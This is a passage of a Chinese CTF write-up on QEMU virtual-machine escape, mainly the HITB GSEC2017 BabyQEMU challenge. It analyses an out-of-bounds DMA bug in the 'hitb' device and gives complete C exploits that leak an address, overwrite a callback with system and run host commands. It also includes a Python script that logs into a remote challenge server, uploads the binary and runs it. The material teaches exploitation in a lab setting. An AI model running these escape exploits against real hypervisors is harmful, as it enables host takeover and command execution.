    printf("[+] rand_r = %#" PRIx64 "  system = %#" PRIx64 "\n", rand_r_addr, system_addr);

    pmio_write(0, 0x114); pmio_write(4, (uint32_t)(system_addr & 0xffffffff));
    pmio_write(0, 0x118); pmio_write(4, (uint32_t)(system_addr >> 32));

    printf("[+] triggering...\n");
    pmio_write(0, 0x0c);
    pmio_write(4, 0x0);
    printf("[+] done\n");
    return 0;
}
```

<div class="blank-gap" style="height:2.00em"></div>

编译

```bash
gcc -m32 -static -O2 -o exp exp.c
```

<div class="blank-gap" style="height:2.00em"></div>

启动qemu

```bash
./run.sh
```

<div class="blank-gap" style="height:2.00em"></div>

将exp传入guest

```bash
scp -P 5555 exp ubuntu@127.0.0.1:/tmp/exp
```

<div class="blank-gap" style="height:2.00em"></div>

在guest中以root运行获取flag

```bash
ssh -p 5555 ubuntu@127.0.0.1 'chmod +x /tmp/exp && sudo /tmp/exp'
```

<img src="/md/qemu逃逸/qemu逃逸_img/41_flag.png" alt="41_flag" width="1626" height="833" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:6.00em"></div>

### [HITB GSEC2017]BABYQEMU

题目可在CTF²做,附件也可在CTF²下载

#### 静态分析

##### 启动

查看启动脚本我们可以得知设备名为hitb

<img src="/md/qemu逃逸/qemu逃逸_img/42_start.png" alt="42_start" width="571" height="231" loading="lazy" decoding="async" />

直接运行的话由于环境问题,此处我报错为

<img src="/md/qemu逃逸/qemu逃逸_img/43_err.png" alt="43_err" width="850" height="83" loading="lazy" decoding="async" />

所以我将启动脚本改为了

```bash
#!/usr/bin/env bash
# HITB GSEC 2017 BabyQEMU 启动脚本（兼容新版系统）
# 用法: ./run.sh [initrd]     默认 ./rootfs.cpio，可传 ./rootfs_exp.cpio
set -euo pipefail
cd "$(dirname "$0")"

# 本机缺少 libaio.so.1，且系统 libcurl 没有 CURL_OPENSSL_3 版本标签
export LD_LIBRARY_PATH="$PWD/lib${LD_LIBRARY_PATH:+:$LD_LIBRARY_PATH}"

INITRD="${1:-./rootfs.cpio}"

KVM=()
[[ -w /dev/kvm ]] && KVM=(-enable-kvm)

exec ./qemu-system-x86_64 \
    -initrd "$INITRD" \
    -kernel ./vmlinuz-4.8.0-52-generic \
    -append 'console=ttyS0 root=/dev/ram oops=panic panic=1' \
    "${KVM[@]}" \
    -monitor /dev/null \
    -m 64M -nographic \
    -L pc-bios \
    -device hitb,id=vda
```

<div class="blank-gap" style="height:2.00em"></div>

启动后和上一题一样,需要登陆,那么我们从rootfs.cpio中获取用户名和密码,可以看到用户名为root的时候是没有密码的,所以登录时我们输入root即可

```bash
mkdir rootfs && cd rootfs
cpio -idm < ../rootfs.cpio
cat etc/passwd
cat etc/shadow
```

<img src="/md/qemu逃逸/qemu逃逸_img/44_login.png" alt="44_login" width="723" height="604" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

和之前的步骤一样,我们直接搜索设备名hitb来寻找函数

<img src="/md/qemu逃逸/qemu逃逸_img/45_hitb_fc.png" alt="45_hitb_fc" width="676" height="404" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

来到`hitb_class_init`函数寻找一下设备号,可以发现设备号是`00:04:0`

<img src="/md/qemu逃逸/qemu逃逸_img/46_pci_1.png" alt="46_pci_1" width="762" height="408" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/47_pci_2.png" alt="47_pci_2" width="740" height="437" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

##### hitb_mmio_read**函数**

ida将此处的第一个参数分析为void,我们需要想上一题一样将参数修改一下让ida识别到结构体

<img src="/md/qemu逃逸/qemu逃逸_img/48_HitbState_1.png" alt="48_HitbState_1" width="1005" height="688" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/49_HitbState_2.png" alt="49_HitbState_2" width="1035" height="618" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

`hitb_mmio_read`函数主要就是根据传入的addr参数来返回不同的结构体字段

<img src="/md/qemu逃逸/qemu逃逸_img/50_hitb_mmio_read.png" alt="50_hitb_mmio_read" width="1008" height="722" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### hitb_mmio_write函数

主要是根据传入的addr来给结构体不同的字段赋值

<img src="/md/qemu逃逸/qemu逃逸_img/51_hitb_mmio_write.png" alt="51_hitb_mmio_write" width="1073" height="675" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### pci_hitb_realize函数

分析`hitb_mmio_read`函数以及`hitb_mmio_write`函数后发现没有明显的可供我们利用的地方,于是我们回到`hitb_class_init`函数,从`pci_hitb_realize`开始分析,当我们在分析`hitb_dma_timer`函数时可以发现存在相对任意地址读写

<img src="/md/qemu逃逸/qemu逃逸_img/52_hitb_class_init.png" alt="52_hitb_class_init" width="863" height="372" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/53_pci_hitb_realize.png" alt="53_pci_hitb_realize" width="1175" height="370" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### hitb_dma_timer函数

因为在`hitb_mmio_write`函数中我们通过可以控制`opaque->dma.src`来控制v2,而v2是dma_buf[v2]的索引,所以我们可以通过指针运算越界来做到相对任意地址读写

```c
// 第16行: 决定要读的源地址
v2 = (unsigned int)(LODWORD(opaque->dma.src) - 0x40000);

// 第27行: buf的数据写入opaque->dma.dst
cpu_physical_memory_rw(opaque->dma.dst, buf, opaque->dma.cnt, 1);
//这行代码的作用是将`buf的opaque->dma.cnt字节数写入物理内存opaque->dma.dst的位置,
//而buf是由(uint8_t *)&opaque->dma_buf[v2];赋值的
```

<div class="blank-gap" style="height:2.00em"></div>

由于我们控制了opaque->dma.dst,所以我们可以控制buf_1

```c
// 第33行: 计算目标地址
buf_1 = (uint8_t *)&opaque[-36] + (unsigned int)opaque->dma.dst - 2824;

// 第35行: opaque->dma.src的数据写入buf_1
cpu_physical_memory_rw(opaque->dma.src, buf_1, opaque->dma.cnt, 0);
```

<div class="blank-gap" style="height:2.00em"></div>

<img src="/md/qemu逃逸/qemu逃逸_img/54_hitb_dma_timer.png.png" alt="54_hitb_dma_timer.png" width="866" height="667" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

由于`dma_buf`存在指针运算越界,接下来我们看一下它的地址的周围,而在`dma_buf`下面是`enc`的函数地址,因此我们通过v2来指针运算越界让`dma_buf[v2]`指向`enc`,后面执行的`cpu_physical_memory_rw` 函数会将`enc` 函数的地址写入到 `opaque->dma.dst` 指向的内存,而我们如果能够访问`opaque->dma.dst` 指向的内存的话,就可以打印这个物理内存所对应的变量来获取程序基地址

<img src="/md/qemu逃逸/qemu逃逸_img/55_dma_buf.png" alt="55_dma_buf" width="725" height="476" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

而第33行的`buf_1 = (uint8_t *)&opaque[-36] + (unsigned int)opaque->dma.dst - 2824;`长的太猎奇了,我们不如直接去看汇编,`[rdi+0B70h]`指向的就是`opaque->dma.dst`,结合`sub eax,40000h`以及`lea rbp,[rdi+rax+0BB8h]`就是`opaque->dma_buf[opaque->dma.dst-0x40000]`,而`dma_buf`与`enc`相差0x1000字节,因此我们只需要控制 `dma.dst` 为 `0x41000`,此时`dma_buf[0x1000]`这个位置放的就是`enc`函数的地址,后续的`cpu_physical_memory_rw(opaque->dma.src, buf_1, opaque->dma.cnt, 0);`函数会将`opaque->dma.src`中的数据读入到`dma_buf[0x1000]`的位置,因此我们可以在客户机内存中(由`src`指定的物理地址处)准备好`system`函数的绝对地址,DMA 会把这个绝对地址搬过去覆盖`enc`

<img src="/md/qemu逃逸/qemu逃逸_img/56_asm.png" alt="56_asm" width="950" height="179" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/57_dst.png" alt="57_dst" width="722" height="532" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

最后我们又利用一次`cpu_physical_memory_rw(opaque->dma.src, buf_1, opaque->dma.cnt, 0);`,将参数`"cat /flag"`写入到`opaque->dma_buf[0]`的位置,进入`(v4 & 4)!=0`分支,通过`opaque->enc((char *)v6,cnt_low)`来调用 `system("cat /flag")`即可

<img src="/md/qemu逃逸/qemu逃逸_img/58_cat_flag.png" alt="58_cat_flag" width="824" height="187" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

##### cpu_physical_memory_rw函数

此处的`cpu_physical_memory_rw`函数是 QEMU 内部内存读写函数,定义为

```c
void cpu_physical_memory_rw(hwaddr addr, uint8_t *buf, int len, int is_write);
```

`addr` (目标物理地址):  由 `*((_QWORD *)opaque + 366)` 计算得出,这是客户机(Guest)视角的物理地址,也是本次内存操作的目标位置

`buf` (数据缓冲区指针):  指向宿主(Host)QEMU 进程内存中的一段数据

`len` (操作长度):  由 `*((_DWORD *)opaque + 734)` 决定,表示要读/写的字节数

`is_write` (操作方向):  `1` 表示写操作,即把 `buf` 里的数据写入到客户机物理地址 `addr` 处;`0` 则表示读操作

<div class="blank-gap" style="height:6.00em"></div>

##### timer_init_tl函数

我们查看`timer_init_tl`函数可以发现`hitb_dma_timer`的地址只是被写入到`QEMUTimer`结构体的ts->cb中,而我们想要触发`hitb_dma_timer`函数,接下来我们继续寻找如何触发该函数

<img src="/md/qemu逃逸/qemu逃逸_img/59_timer_init_tl.png" alt="59_timer_init_tl" width="1189" height="229" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/60_QEMUTimer.png" alt="60_QEMUTimer" width="723" height="319" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:6.00em"></div>

##### timer_mod函数

而我们在`hitb_mmio_write`函数中的36行可以发现`timer_mod`使用到了这个结构体,跟进后发现`timerlist_notify(timer_list);`会通知qemu主循环存在定时器,因此我们可以通过 `mmio_write(0x98, 0x1 | 2)` 向 QEMU 注册一个定时任务,然后通过 `sleep` 让出 CPU,QEMU 的主循环在时间到达后,从定时器链表中取出任务,然后调用`hitb_dma_timer`

<img src="/md/qemu逃逸/qemu逃逸_img/61_find_timer_mod.png" alt="61_find_timer_mod" width="1077" height="631" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/62_time_mod.png" alt="62_time_mod" width="616" height="132" loading="lazy" decoding="async" />

<img src="/md/qemu逃逸/qemu逃逸_img/63_timer_mod_ns.png" alt="63_timer_mod_ns" width="694" height="395" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:4.00em"></div>

#### EXP

<div class="blank-gap" style="height:2.00em"></div>

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <unistd.h>

#define PAGE_SHIFT 12
#define PAGE_SIZE  (1 << PAGE_SHIFT)

static unsigned char *mmio_mem;

static uint64_t gva_to_gpa(void *addr) {
    uint64_t page = 0;
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) { perror("pagemap"); exit(1); }
    off_t off = ((uint64_t)addr >> PAGE_SHIFT) << 3;
    if (pread(fd, &page, 8, off) != 8) { perror("pread"); exit(1); }
    close(fd);
    return ((page & 0x7fffffffffffffULL) << PAGE_SHIFT) | ((uint64_t)addr & 0xfff);
}

static void mmio_write(uint64_t off, uint64_t val) {
    *(volatile uint64_t *)(mmio_mem + off) = val;
}

int main(void) {
    setbuf(stdout, NULL);
    int fd = open("/sys/devices/pci0000:00/0000:00:04.0/resource0", O_RDWR | O_SYNC);
    if (fd < 0) { perror("open resource0"); return 1; }
    mmio_mem = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (mmio_mem == MAP_FAILED) { perror("mmap"); return 1; }

    uint64_t enc = 0;
    printf("[*] &enc=%p gpa=%#lx\n", &enc, (unsigned long)gva_to_gpa(&enc));

    /* 1 把设备里 0x1bb8 的 &hitb_enc 读出来 */
    mmio_write(0x80, 0x41000);
    mmio_write(0x88, gva_to_gpa(&enc));
    mmio_write(0x90, 8);
    mmio_write(0x98, 0x1 | 0x2);
    sleep(1);
    printf("[*] leaked &hitb_enc = %#lx\n", (unsigned long)enc);

    uint64_t system_plt = enc - 0x862b8;
    printf("[*] system@plt      = %#lx\n", (unsigned long)system_plt);

    /* 2 用 system@plt 覆盖设备回调指针 */
    mmio_write(0x80, gva_to_gpa(&system_plt));
    mmio_write(0x88, 0x41000);
    mmio_write(0x90, 8);
    mmio_write(0x98, 0x1);
    sleep(1);

    /* 3 命令写到设备缓冲区,然后触发回调 */
    char cmd[] = "cat '/home/chipfesen/work/iot/ctf/qemu逃逸/[HITB GSEC2017]BABYQEMU/flag'; echo '--- host id ---'; id";
    printf("[*] cmd=%s\n", cmd);
    mmio_write(0x80, gva_to_gpa(cmd));
    mmio_write(0x88, 0x40000);
    mmio_write(0x90, strlen(cmd) + 1);
    mmio_write(0x98, 0x1 | 0x4);
    sleep(1);
    printf("[*] done\n");
    return 0;
}
```

<div class="blank-gap" style="height:2.00em"></div>

编译

```bash
gcc -O2 -static -o exp exp.c
```

<div class="blank-gap" style="height:2.00em"></div>

传入 initramfs

```bash
cp exp rootfs/
(cd rootfs && find . -print0 | cpio --null -o -H newc > ../rootfs_exp.cpio)
```

<div class="blank-gap" style="height:2.00em"></div>

启动

```bash
./run.sh ./rootfs_exp.cpio
```

<img src="/md/qemu逃逸/qemu逃逸_img/64_flag.png" alt="64_flag" width="826" height="361" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:2.00em"></div>

#### 远程执行EXP

exp_small.c

需要编译exp_small.c

```c
/* BabyQEMU 逃逸 —— 无 libc 版本(x86_64, raw syscall)
 * 自动在 00:03.0 ~ 00:06.0 中寻找 vendor:device = 1234:2333 的 hitb 设备
 */
typedef unsigned long u64;
typedef long i64;
typedef unsigned int u32;

static inline i64 sc3(i64 n, i64 a, i64 b, i64 c)
{
    i64 r;
    __asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c)
                     : "rcx", "r11", "memory");
    return r;
}
static inline i64 sc4(i64 n, i64 a, i64 b, i64 c, i64 d)
{
    register i64 r10 __asm__("r10") = d;
    i64 r;
    __asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10)
                     : "rcx", "r11", "memory");
    return r;
}
static inline i64 sc6(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f)
{
    register i64 r10 __asm__("r10") = d;
    register i64 r8  __asm__("r8")  = e;
    register i64 r9  __asm__("r9")  = f;
    i64 r;
    __asm__ volatile("syscall" : "=a"(r)
                     : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8), "r"(r9)
                     : "rcx", "r11", "memory");
    return r;
}
static i64 sys_open(const char *p, i64 fl) { return sc3(2, (i64)p, fl, 0); }
static i64 sys_read(i64 fd, void *p, i64 n) { return sc3(0, fd, (i64)p, n); }
static i64 sys_write(i64 fd, const void *p, i64 n) { return sc3(1, fd, (i64)p, n); }
static i64 sys_close(i64 fd) { return sc3(3, fd, 0, 0); }
static i64 sys_pread(i64 fd, void *p, i64 n, i64 off) { return sc4(17, fd, (i64)p, n, off); }
static void *sys_mmap(void *a, u64 len, i64 prot, i64 fl, i64 fd, i64 off)
{
    return (void *)sc6(9, (i64)a, (i64)len, prot, fl, fd, off);
}
static void sys_sleep(i64 ms)
{
    i64 ts[2];
    ts[0] = ms / 1000;
    ts[1] = (ms % 1000) * 1000000;
    sc3(35, (i64)ts, 0, 0);
}
static void sys_exit(i64 c) { sc3(60, c, 0, 0); for (;;) {} }
static void msg(const char *s) { i64 n = 0; while (s[n]) n++; sys_write(1, s, n); }

static u64 mmio;

static u64 gva_to_gpa(void *addr)
{
    i64 fd = sys_open("/proc/self/pagemap", 0);
    u64 page = 0;
    if (fd < 0) return 0;
    sys_pread(fd, &page, 8, ((u64)addr >> 12) << 3);
    sys_close(fd);
    return ((page & 0x7fffffffffffffUL) << 12) | ((u64)addr & 0xfff);
}
static void mmio_write(u64 off, u64 val) { *(volatile u64 *)(mmio + off) = val; }

static int x_index(char *s) { int i = 0; while (s[i] != 'X') i++; return i; }

static u64 find_hitb(void)
{
    static char vp[] = "/sys/devices/pci0000:00/0000:00:0X.0/vendor";
    static char rp[] = "/sys/devices/pci0000:00/0000:00:0X.0/resource0";
    static char what[6];
    int xv = x_index(vp), xr = x_index(rp);

    for (int slot = 3; slot <= 6; slot++) {
        vp[xv] = (char)('0' + slot);
        i64 fd = sys_open(vp, 0);
        if (fd < 0) continue;
        i64 n = sys_read(fd, what, 6);
        sys_close(fd);
        if (n != 6) continue;
        if (!(what[0] == '0' && what[1] == 'x' && what[2] == '1' &&
              what[3] == '2' && what[4] == '3' && what[5] == '4')) continue;

        rp[xr] = (char)('0' + slot);
        i64 rfd = sys_open(rp, 2 /*O_RDWR*/);
        if (rfd < 0) continue;
        void *m = sys_mmap(0, 0x1000, 3, 1, rfd, 0);
        if ((i64)m < 0) continue;
        return (u64)m;
    }
    return 0;
}

/* 在宿主上由 sh -c 执行 */
static const char CMD[] = "echo PWNED; cat /flag; cat /root/flag; cat flag; id";

void _start(void)
{
    msg("[*] exp running\n");
    mmio = find_hitb();
    if (!mmio) { msg("[-] hitb not found\n"); sys_exit(1); }

    u64 enc = 0;
    mmio_write(0x80, 0x41000);           /* dma.src -> dev+0x1bb8 (&hitb_enc) */
    mmio_write(0x88, gva_to_gpa(&enc));  /* dma.dst -> guest buffer */
    mmio_write(0x90, 8);
    mmio_write(0x98, 0x1 | 0x2);         /* start, dev->guest */
    sys_sleep(200);
    msg("[*] leaked\n");

    u64 system_plt = enc - 0x862b8;      /* hitb_enc - 0x862b8 == system@plt */
    mmio_write(0x80, gva_to_gpa(&system_plt)); /* guest -> dev+0x1bb8 */
    mmio_write(0x88, 0x41000);
    mmio_write(0x90, 8);
    mmio_write(0x98, 0x1);
    sys_sleep(200);

    u32 n = 0;
    while (CMD[n]) n++;
    mmio_write(0x80, gva_to_gpa((void *)CMD)); /* 命令串 -> dev+0xbb8 */
    mmio_write(0x88, 0x40000);
    mmio_write(0x90, n + 1);
    mmio_write(0x98, 0x1 | 0x4);         /* 触发 call *0x1bb8 -> system(buf) */
    sys_sleep(1500);
    msg("[*] triggered\n");
    sys_exit(0);
}
```

<div class="blank-gap" style="height:4.00em"></div>

exp_remote.py

```python
import base64
import os
import socket
import ssl
import sys
import time

HOST = os.environ.get("TARGET_HOST", "ef0847ffcc300cc2c6824052.tcp-ctf2.dasctf.com")
PORT = int(os.environ.get("TARGET_PORT", "9999"))
USE_SSL = os.environ.get("NO_SSL") != "1"
if os.environ.get("LOCAL_QEMU") == "1":
    HOST, PORT, USE_SSL = "127.0.0.1", 5559, False

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, "exp_small")


# ---------------------------------------------------------------- tube
class SocketTube:
    """极简 pwntools remote 兼容层(没装 pwntools 时使用)"""

    def __init__(self, host, port, use_ssl=False, sni=None, timeout=20):
        s = socket.create_connection((host, port), timeout=timeout)
        if use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=sni or host)
        self.s = s
        self.buf = b""

    def send(self, data):
        self.s.sendall(data)

    def sendline(self, data=b""):
        self.send(data + b"\n")

    def _fill(self, t):
        self.s.settimeout(t)
        try:
            d = self.s.recv(65536)
        except socket.timeout:
            return False
        except OSError:
            return False
        if not d:
            return False
        self.buf += d
        return True

    def recvuntil(self, token, timeout=20):
        end = time.time() + timeout
        while token not in self.buf and time.time() < end:
            self._fill(min(1.0, max(0.05, end - time.time())))
        i = self.buf.find(token)
        if i < 0:
            out, self.buf = self.buf, b""
            return out
        out = self.buf[: i + len(token)]
        self.buf = self.buf[i + len(token):]
        return out

    def recvrepeat(self, timeout=5):
        end = time.time() + timeout
        out = b""
        while time.time() < end:
            if self._fill(0.5):
                out += self.buf
                self.buf = b""
        return out

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def remote(host, port, ssl=False, sni=None, timeout=20, **kw):
    try:
        from pwn import remote as pwn_remote  # noqa
    except ImportError:
        return SocketTube(host, port, use_ssl=ssl, sni=sni, timeout=timeout)
    try:
        return pwn_remote(host, port, ssl=ssl, sni=sni, timeout=timeout, **kw)
    except TypeError:
        return pwn_remote(host, port, ssl=ssl, timeout=timeout, **kw)


# ---------------------------------------------------------------- main
def main():
    if not os.path.exists(BIN):
        sys.exit("[-] 找不到 %s,先编译 exp_small" % BIN)

    print("[*] connecting %s:%d (ssl=%s)" % (HOST, PORT, USE_SSL))
    io = remote(HOST, PORT, ssl=USE_SSL, sni=HOST, timeout=20)

    # 1 登录(root,空密码)
    head = io.recvuntil(b"login:", timeout=90)
    print("[*] banner tail:", head[-80:].decode(errors="replace").strip())
    io.sendline(b"root")
    time.sleep(1)
    r = io.recvrepeat(3)
    if b"assword" in r:
        io.sendline(b"")
        time.sleep(1)
        r = io.recvrepeat(2)
    io.sendline(b"echo SHELL_OK")
    io.recvuntil(b"SHELL_OK", timeout=15)
    print("[+] got shell")

    # 2 关回显,避免 base64 内容被回显
    io.sendline(b"stty -echo; echo ECHO_OFF")
    io.recvuntil(b"ECHO_OFF", timeout=10)

    # 3 base64 上传
    data = base64.b64encode(open(BIN, "rb").read())
    print("[*] uploading %d bytes (b64 %d)" % (os.path.getsize(BIN), len(data)))
    io.sendline(b"cat > /tmp/e.b64 <<'EOF'")
    for i in range(0, len(data), 76):
        io.sendline(data[i:i + 76])
    io.sendline(b"EOF")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e; chmod +x /tmp/e; echo UP_OK; ls -l /tmp/e")
    io.recvuntil(b"UP_OK", timeout=60)
    print("[+] uploaded")

    # 4 运行,收集输出
    io.sendline(b"/tmp/e")
    out = io.recvrepeat(15)
    text = out.decode(errors="replace")
    print("=" * 60)
    print(text)
    print("=" * 60)

    import re
    hits = re.findall(r"[A-Za-z0-9_]+\{[^}\n]*\}", text)
    if hits:
        print("[+] FLAG:", hits[-1])
    elif "PWNED" not in text:
        print("[!] 没看到宿主输出 —— 目标可能把 QEMU 的 stdout 接到了别处")
    io.close()


if __name__ == "__main__":
    main()
```

<img src="/md/qemu逃逸/qemu逃逸_img/65_remote_flag.png" alt="65_remote_flag" width="756" height="598" loading="lazy" decoding="async" />

<div class="blank-gap" style="height:8.00em"></div>

## 参考文章

https://zikh26.github.io/posts/fabe43ff.html

https://bbs.kanxue.com/thread-265501-1.htm

https://xuanxuanblingbling.github.io/ctf/pwn/2022/06/09/qemu/
